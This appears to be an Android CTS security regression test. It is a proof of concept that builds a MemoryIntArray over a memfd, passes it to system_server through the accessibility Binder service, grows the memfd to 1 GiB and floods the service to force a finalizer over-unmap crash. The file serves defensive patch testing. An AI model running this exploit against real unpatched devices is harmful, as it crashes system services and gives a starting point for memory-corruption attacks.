/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.bug_498720726.poc;

import static org.junit.Assume.assumeNoException;
import static org.junit.Assume.assumeNotNull;
import static org.junit.Assume.assumeTrue;

import android.content.Context;
import android.os.Build;
import android.os.IBinder;
import android.os.Parcel;
import android.os.Parcelable;
import android.os.ParcelFileDescriptor;
import android.os.SystemClock;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;

import androidx.test.ext.junit.runners.AndroidJUnit4;
import androidx.test.platform.app.InstrumentationRegistry;

import org.junit.Test;
import org.junit.runner.RunWith;

import java.io.FileDescriptor;
import java.lang.reflect.Method;

/**
 * PoC for MemoryIntArray finalizer over-unmap in system_server.
 */
@RunWith(AndroidJUnit4.class)
public class DeviceTest {

    private static final String TAG = "bug_498720726.poc";

    private static final String IFACE = "android.view.accessibility.IAccessibilityManager";

    private static final int TXN_sendAccessibilityEvent = IBinder.FIRST_CALL_TRANSACTION + 1;

    private static final long ANCHOR_SIZE = 4096L;
    private static final long DEFAULT_OVERUNMAP_SIZE = 0x40000000L; // 1 GiB

    private static final int  GC_PRESSURE_ITERS  = 50000;
    private static final int  GC_PRESSURE_BATCH  = 100;
    private static final long GC_PRESSURE_PAUSE_MS = 10;

    static {
        System.loadLibrary("bug498720726_jni");
    }

    private static native int nMemfdCreate();
    private static native int nFtruncate(int fd, long size);

    // Strong references to avoid finalizers running prematurely
    private Parcelable miaLocal;
    private ParcelFileDescriptor memfdDup;

    @Test
    public void testbug_498720726_poc() {
        try {
            long overunmapSize = DEFAULT_OVERUNMAP_SIZE;

	    assumeTrue("This test case does not run on builds older than Android 16.1",
                       Build.VERSION.SDK_INT_FULL >= Build.VERSION_CODES_FULL.BAKLAVA_1);

            // ── Step 1: unsealed memfd ────────────────────────────────────
            int fd = nMemfdCreate();
            assumeTrue("memfd_create failed", fd >= 0);
            int rc = nFtruncate(fd, ANCHOR_SIZE);
            assumeTrue("ftruncate failed", rc >= 0);

            memfdDup = ParcelFileDescriptor.fromFd(fd);
            FileDescriptor jfd = memfdDup.getFileDescriptor();

            // ── Step 2: synthesize a MemoryIntArray wrapping our memfd ────
            Parcel tmp = Parcel.obtain();
            tmp.writeString("android.util.MemoryIntArray");
            tmp.writeParcelable(memfdDup, 0);
            tmp.writeInt(0);
            tmp.setDataPosition(0);

            @SuppressWarnings("deprecation")
            Parcelable mia = tmp.readParcelable(getClass().getClassLoader());
            tmp.recycle();

            assumeNotNull("readParcelable returned null", mia);
            miaLocal = mia;

            // ── Step 3: build the event ───────────────────────────────────
            Context context = InstrumentationRegistry.getInstrumentation().getContext();
            AccessibilityEvent ev = new AccessibilityEvent();
            ev.setPackageName(context.getPackageName());
            ev.setParcelableData(mia);

            IBinder binder = getAccessibilityBinder();
            assumeNotNull("no accessibility binder", binder);

            // ── Step 4: send the gadget transaction ───────────────────────
            Parcel data = Parcel.obtain();
            Parcel reply = Parcel.obtain();
            data.writeInterfaceToken(IFACE);
            data.writeInt(1);                 // non-null (readTypedObject)
            ev.writeToParcel(data, 0);        // device-correct layout
            data.writeInt(0);                 // userId

            binder.transact(TXN_sendAccessibilityEvent, data, reply, 0);
            try {
                reply.readException();
            } catch (Throwable t) {
                assumeNoException("gadget transaction threw an exception", t);
            }
            data.recycle();
            reply.recycle();

            ev.setParcelableData(null);

            SystemClock.sleep(200);

            // ── Step 5: grow the inode ────────────────────────────────────
            rc = nFtruncate(fd, overunmapSize);
            assumeTrue("grow ftruncate failed", rc >= 0);

            // ── Step 6: induce GC ─────────────────────────────────────────
            AccessibilityEvent pressure = new AccessibilityEvent();
            pressure.setPackageName(context.getPackageName());
            for (int i = 0; i < GC_PRESSURE_ITERS; i += GC_PRESSURE_BATCH) {
                for (int j = 0; j < GC_PRESSURE_BATCH; j++) {
                    Parcel p = Parcel.obtain();
                    p.writeInterfaceToken(IFACE);
                    p.writeInt(1);
                    pressure.writeToParcel(p, 0);
                    p.writeInt(0);
                    try {
                        binder.transact(TXN_sendAccessibilityEvent, p, null, IBinder.FLAG_ONEWAY);
                    } catch (Throwable t) {
                        SystemClock.sleep(50);
                    }
                    p.recycle();
                }
                SystemClock.sleep(GC_PRESSURE_PAUSE_MS);
            }

            // Wait up to 30s for the finalizer to fire in system_server.
            // If the bug triggers a crash, the host will detect it.
            SystemClock.sleep(30000);

        } catch (Exception e) {
            assumeNoException(e);
        }
    }

    private static IBinder getAccessibilityBinder() throws Exception {
        Class<?> sm = Class.forName("android.os.ServiceManager");
        Method m = sm.getMethod("getService", String.class);
        return (IBinder) m.invoke(null, "accessibility");
    }
}
